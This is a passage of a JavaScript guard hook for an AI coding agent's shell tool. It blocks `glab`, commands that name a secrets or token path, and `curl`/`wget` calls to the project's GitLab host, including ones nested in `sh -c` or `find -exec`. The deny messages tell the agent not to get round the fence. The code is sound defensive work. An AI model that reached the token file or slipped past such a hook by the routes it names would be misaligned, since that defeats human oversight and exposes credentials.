  '`report_*`/`comment_*`/`park_*`/`status_transition`/`handoff_*` for everything else. See ' +
  '`docs/mcp-gitlab.md` for the full inventory. If none of these covers what you actually need, that ' +
  'is a missing MCP tool to raise, not a reason to fall back to `glab` — the only carve-out this fence ' +
  'recognizes is `git` itself.';

function curlDenyMessage(hostHit) {
  return (
    '**Blocked: direct HTTP call to the project\'s GitLab host (`' + hostHit + '`) bypasses the ' +
    'mcp-gitlab fence (#248/#259).** Use the `mcp__mcp-gitlab-<role>__*` tools instead of `curl`/' +
    '`wget` against it — see `docs/mcp-gitlab.md` for the full inventory. If no existing tool covers ' +
    'the call you are trying to make, that is a missing MCP tool to raise, not a reason to reach for ' +
    '`curl`/`wget` directly. The only carve-out this fence recognizes is `git` itself.'
  );
}

const CURL_HOST_UNKNOWN_MESSAGE =
  '**Blocked: direct `curl`/`wget` call — this project\'s GitLab host could not be determined.** ' +
  '`.mcp.json` at this branch\'s git HEAD is missing, unreadable, malformed, or declares more than one ' +
  'distinct `MCP_GITLAB_HOST` value, so the mcp-gitlab fence (#248/#259) cannot tell this call apart ' +
  'from a direct GitLab access it exists to deny — a configuration failure never results in a permitted ' +
  'call. Fix `.mcp.json` (and commit it — this hook reads git HEAD, never an uncommitted working-tree ' +
  'edit) if this call was actually meant to reach GitLab, or use the `mcp__mcp-gitlab-<role>__*` tools ' +
  'instead. If this call genuinely targets an unrelated host, it is still denied while the ' +
  'configuration cannot confirm that — the only carve-out this fence recognizes is `git` itself.';

const PAT_DENY_MESSAGE =
  '**Blocked: this command references a path under the secrets directory.** The mcp-gitlab server ' +
  'already reads its own role\'s token directly — nothing an agent needs to do requires referencing the ' +
  'token file (#248/#259: a session that can reach the file has not been deprived of anything). This ' +
  'applies to ANY command that names such a path, not only a "reading" one — the only carve-out this ' +
  'fence recognizes anywhere is `git` itself. If a command genuinely needs a human\'s credential outside ' +
  'the MCP\'s coverage, compose it as text and hand it to the human to run in their OWN external ' +
  'terminal — never paste it back into this session with the `!` prefix, which goes through the Bash ' +
  'tool and is denied by this very hook. See the "Escape hatch" section of `docs/mcp-gitlab.md`.';

/**
 * Evaluates ONE already-tokenized segment (a `find -exec` clause's own
 * tokens, or a top-level/`-c`-nested segment handed in by
 * `evaluateCommandString()` below) against every check this hook makes.
 * Returns `null` on allow, or a deny-message string. `depth` bounds BOTH
 * kinds of recursion this function can trigger — a `sh -c`/`bash -c` inner
 * string (via `evaluateCommandString()`) and a `find -exec` clause (via
 * itself, directly) — against the same `MAX_RECURSION_DEPTH`, so neither
 * shape can be chained arbitrarily deep.
 */
function checkSegment(segment, depth, getHostResult) {
  const { command, args } = resolveCommand(segment);
  if (command === null) return null;
  const base = shellTokenize.commandBasename(command);

  // Carve-out: `git`, and only `git` — skip EVERY check below for this
  // segment, including the secrets-path check (see the header comment).
  if (base === 'git') return null;

  if (base === 'glab') return GLAB_DENY_MESSAGE;

  if (SECRETS_PATH_RE.test(command) || args.some((a) => SECRETS_PATH_RE.test(a))) {
    return PAT_DENY_MESSAGE;
  }

  if (CURL_LIKE.has(base)) {
    const hostResult = getHostResult();
    if (!hostResult.known) return CURL_HOST_UNKNOWN_MESSAGE;
    const hostHit = args.find((a) => argMatchesHost(a, hostResult.patterns));
    if (hostHit !== undefined) return curlDenyMessage(hostHit);
  }

  if (SHELL_WRAPPERS.has(base) && depth < MAX_RECURSION_DEPTH) {
    const cIdx = findShellDashC(args);
    if (cIdx !== -1 && cIdx + 1 < args.length) {
      const inner = args[cIdx + 1];
      const nested = evaluateCommandString(inner, depth + 1, getHostResult);
      if (nested !== null) return nested;
    }
  }

  if (base === 'find' && depth < MAX_RECURSION_DEPTH) {
    for (const execArgs of extractFindExecSegments(args)) {
      const nested = checkSegment(execArgs, depth + 1, getHostResult);
      if (nested !== null) return nested;
    }
  }

  return null;
}

/**
 * Evaluates one command-line STRING (the top-level `tool_input.command`, or
 * the inner string of a `sh -c "..."`/`bash -c "..."` recursion) against
 * every check this hook makes, by tokenizing it into segments and checking
 * each one with `checkSegment()` above. Returns `null` on allow, or a
 * deny-message string. `depth` bounds the `-c` recursion (see
 * `MAX_RECURSION_DEPTH`).
 */
function evaluateCommandString(commandText, depth, getHostResult) {
  const segments = shellTokenize.groupSegments(shellTokenize.tokenize(commandText));

  for (const segment of segments) {
    const verdict = checkSegment(segment, depth, getHostResult);
    if (verdict !== null) return verdict;
  }

  return null;
}

function main() {
  let input;
  try {
    input = JSON.parse(readStdin());
  } catch {
    return allow();
  }

  const command = input && input.tool_input && input.tool_input.command;
  if (typeof command !== 'string' || command.trim() === '') return allow();

  // The shared tokenizer failed to load at require time — fail open rather
  // than crash (see the header comment).
  if (!shellTokenize) return allow();

  // Host discovery shells out to `git`; compute it at most once per
  // invocation, and only if a curl/wget segment actually needs it.
  let hostResultCache;
  const getHostResult = () => {
    if (hostResultCache === undefined) hostResultCache = discoverGitlabHostResult();
    return hostResultCache;
  };

  const verdict = evaluateCommandString(command, 0, getHostResult);
  if (verdict !== null) return deny(verdict);
  return allow();
}

try {
  main();
} catch {
  // Fail-open on any unexpected error — same discipline as the other hooks
  // in this file's family: a broken guard must never block every Bash call.
  allow();
}
